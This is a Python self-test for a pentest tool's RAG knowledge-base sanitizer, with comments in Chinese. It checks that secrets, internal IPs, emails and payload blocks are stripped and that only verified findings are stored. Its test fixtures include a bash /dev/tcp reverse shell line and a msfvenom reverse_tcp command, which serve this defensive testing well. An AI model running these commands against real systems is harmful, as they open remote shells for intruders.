"""RAG 知识库自检。

不依赖 pytest，直接跑：

    E:\\apt_tool\\.venv\\Scripts\\python.exe rag\\selftest.py

重点验证清洗器是否真的挡住了不该入库的东西 ——
这是知识库最容易出事的地方（凭据与客户数据跨项目流动）。
"""

from __future__ import annotations

import os
import sys
import tempfile
from pathlib import Path

# 必须在导入 pts_rag 之前设置：CONFIG 在模块导入时读取环境变量
_TMP = tempfile.mkdtemp(prefix="pts_rag_selftest_")
os.environ["PTS_RAG_DATA"] = _TMP
os.environ["PTS_RAG_REQUIRE_VERIFIED"] = "1"
os.environ["PTS_RAG_REDACT_EMAILS"] = "1"
os.environ["PTS_RAG_REDACT_PUBLIC_IPS"] = "0"

sys.path.insert(0, str(Path(__file__).resolve().parent))

from pts_rag.config import CONFIG  # noqa: E402
from pts_rag.sanitize import SanitizePolicy, eligible_for_ingest, sanitize  # noqa: E402
from pts_rag.store import STORE  # noqa: E402

PASS = 0
FAIL = 0


def check(ok: bool, name: str, detail: str = "") -> None:
    global PASS, FAIL
    if ok:
        PASS += 1
        print(f"  PASS  {name}")
    else:
        FAIL += 1
        print(f"  FAIL  {name}  <- {detail}")


def section(title: str) -> None:
    print(f"\n== {title}")


def policy(**kw) -> SanitizePolicy:
    return SanitizePolicy(**kw)


# --------------------------------------------------------------------- 脱敏

section("硬性脱敏：密钥")

AWS = "AKIAIOSFODNN7EXAMPLE"
r = sanitize(f"配置里发现了访问密钥 {AWS}，可用于访问对象存储。")
check(AWS not in r.text and r.ok, "AWS access key 被抹除")
check("aws_access_key" in r.counts, "记录了脱敏类型", str(r.counts))

JWT = ("eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9."
       "eyJzdWIiOiIxMjM0NTY3ODkwIn0."
       "SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c")
r = sanitize(f"会话令牌 {JWT} 未绑定 IP，可重放。")
check(JWT not in r.text, "JWT 被抹除")

PK = ("-----BEGIN RSA PRIVATE KEY-----\n"
      "MIIEowIBAAKCAQEA1234567890abcdefghijklmnopqrstuvwxyz\n"
      "-----END RSA PRIVATE KEY-----")
r = sanitize(f"服务器上找到私钥：\n{PK}\n可以用于横向登录。")
check("BEGIN RSA PRIVATE KEY" not in r.text, "私钥块被抹除")
check("横向登录" in r.text, "私钥块周围的分析文字保留")

r = sanitize("连接串：postgresql://admin:S3cr3tP@ssw0rd@db.internal/app")
check("S3cr3tP@ssw0rd" not in r.text, "URL 内嵌口令被抹除")

r = sanitize("配置文件里 password = hunter2hunter2 是默认口令，未随部署修改，可被用于登录管理后台。")
check("hunter2hunter2" not in r.text, "赋值形式的口令被抹除")

r = sanitize("该字段的赋值形式为 password = [已脱敏:assigned_secret]，属于历史遗留写法，"
             "本条记录用于验证清洗器不会对已占位的行二次脱敏。")
check(r.ok, "已占位的行不会误伤", str(r.rejects))
check(r.counts.get("assigned_secret", 0) == 0, "已占位的行不会被二次脱敏", str(r.counts))

section("硬性剥离：二进制与载荷")

BLOB = "A" * 300
r = sanitize(f"响应体里包含一段编码后的载荷：{BLOB} 解码后是 shellcode")
check(BLOB not in r.text, "长 base64 块被剥离")
check("binary_blob" in r.counts, "记录了二进制块剥离", str(r.counts))

PAYLOAD_DOC = """命令执行漏洞验证过程：

在参数处注入以下内容即可建立反向连接：

```
bash -i >& /dev/tcp/203.0.113.9/4444 0>&1
```

该漏洞的根因是未过滤命令分隔符，缓解措施见下节。
"""
r = sanitize(PAYLOAD_DOC)
check("/dev/tcp" not in r.text, "载荷代码块被剥离")
check("根因是未过滤命令分隔符" in r.text, "载荷周围的分析文字保留")
check("payload_block" in r.counts, "记录了载荷剥离", str(r.counts))

r = sanitize("本次评估使用了 msfvenom 生成测试载荷，但载荷本身不入库。")
check("msfvenom" in r.text, "正文提到工具名不会被误判（只剥代码块）")

section("硬性脱敏：内网地址")

r = sanitize("受影响主机 10.20.30.15 与 192.168.1.100 均可访问。")
check("10.20.30.15" not in r.text, "10.x 内网地址被抹除")
check("192.168.1.100" not in r.text, "192.168.x 内网地址被抹除")
check("受影响主机" in r.text, "句子结构保留")

r = sanitize("目标 203.0.113.10 存在该问题。", policy(redact_public_ips=False))
check("203.0.113.10" in r.text, "公网地址默认保留（可配置为抹除）")

r = sanitize("目标 203.0.113.10 存在该问题。", policy(redact_public_ips=True))
check("203.0.113.10" not in r.text, "开启后公网地址被抹除")

section("可配置脱敏")

r = sanitize("发现者 alice@example.com 在报告中提到该问题。", policy(redact_emails=True))
check("alice@example.com" not in r.text, "邮箱被抹除")

r = sanitize("发现者 alice@example.com 在报告中提到该问题。", policy(redact_emails=False))
check("alice@example.com" in r.text, "关闭后邮箱保留")

section("归一化与拒收")

r = sanitize("\x1b[31m红色的报错\x1b[0m\r\n\r\n\r\n\r\n后续内容")
check("\x1b" not in r.text, "ANSI 控制序列被清除")
check("\r" not in r.text, "回车被规范化")

r = sanitize("太短")
check(not r.ok and any("过短" in x for x in r.rejects), "过短内容被拒", str(r.rejects))

whole_payload = "```\nmsfvenom -p windows/x64/shell_reverse_tcp LHOST=1.2.3.4 -f exe\n```\n"
r = sanitize(whole_payload)
check(not r.ok, "整篇就是载荷的内容被拒", str(r.rejects))

r = sanitize("")
check(not r.ok, "空内容被拒")

# --------------------------------------------------------------------- 入库资格

section("入库资格门禁")

ok, why = eligible_for_ingest(confidence="high", verified=True, require_verified=True)
check(ok, "高置信度 + 已验证 -> 通过")

ok, why = eligible_for_ingest(confidence="medium", verified=True, require_verified=True)
check(ok, "中置信度 + 已验证 -> 通过")

ok, why = eligible_for_ingest(confidence="medium", verified=False, require_verified=True)
check(not ok, "中置信度但未验证 -> 拒", why)

ok, why = eligible_for_ingest(confidence="low", verified=True, require_verified=True)
check(not ok, "低置信度 -> 拒（即使已验证）", why)

ok, why = eligible_for_ingest(confidence="low", verified=False, require_verified=True,
                              operator_override=True)
check(not ok, "低置信度 + 操作员标记 -> 仍然拒", why)

ok, why = eligible_for_ingest(confidence="medium", verified=False, require_verified=True,
                              operator_override=True)
check(ok, "中置信度 + 操作员显式标记 -> 通过（但标注未验证）", why)

# --------------------------------------------------------------------- 存储与检索

section("存储与检索（LangChain BM25）")

good = {
    "title": "订单接口水平越权",
    "text": ("已认证用户可以通过替换订单 ID 读取他人订单。"
             "服务端未做归属校验，仅依赖前端隐藏 ID。"
             "验证方式：使用账号 A 的会话请求账号 B 的订单号，返回了对方数据。"
             "缓解措施：在服务端做对象级授权校验。"),
    "confidence": "high",
    "verified": True,
    "engagement_id": "eng-test",
    "tool": "manual",
}

bad = {
    "title": "未验证的推测",
    "text": "看起来这个参数可能存在注入问题，但没有实际验证。",
    "confidence": "low",
    "verified": False,
}

outcome = STORE.ingest(collection="eng-test", records=[good, bad])
check(outcome.accepted == 1 and outcome.rejected == 1,
      "只入库符合门禁的那一条", f"accepted={outcome.accepted} rejected={outcome.rejected}")
check(STORE.list_collections().get("eng-test", 0) > 0, "collection 已建立文档")

hits = STORE.query(text="越权 订单", collections=["eng-test"], top_k=3)
check(len(hits) > 0, "中文查询能检索到内容", f"hits={len(hits)}")
if hits:
    check("越权" in hits[0]["text"] or "订单" in hits[0]["text"],
          "检索结果相关", hits[0]["text"][:60])
    check(hits[0]["metadata"].get("verified") is True, "元数据带上了已验证标记")

hits2 = STORE.query(text="订单 越权", collections=["other-engagement"], top_k=3)
check(len(hits2) == 0, "collection 隔离：另一个 collection 查不到")

# 同一条内容重复入库应被清洗器与门禁正常处理（不做去重，但不应报错）
outcome2 = STORE.ingest(collection="eng-test", records=[good])
check(outcome2.accepted == 1, "重复入库不报错")

section("服务端配置")

check(CONFIG.require_verified, "默认要求已验证")
check(CONFIG.redact_emails, "默认脱敏邮箱")
check(not CONFIG.embedding.enabled, "默认不启用向量后端（离线可用）")

# --------------------------------------------------------------------- 汇总

print()
print("-" * 44)
print(f"  通过 {PASS}   失败 {FAIL}")
print("-" * 44)

sys.exit(0 if FAIL == 0 else 1)
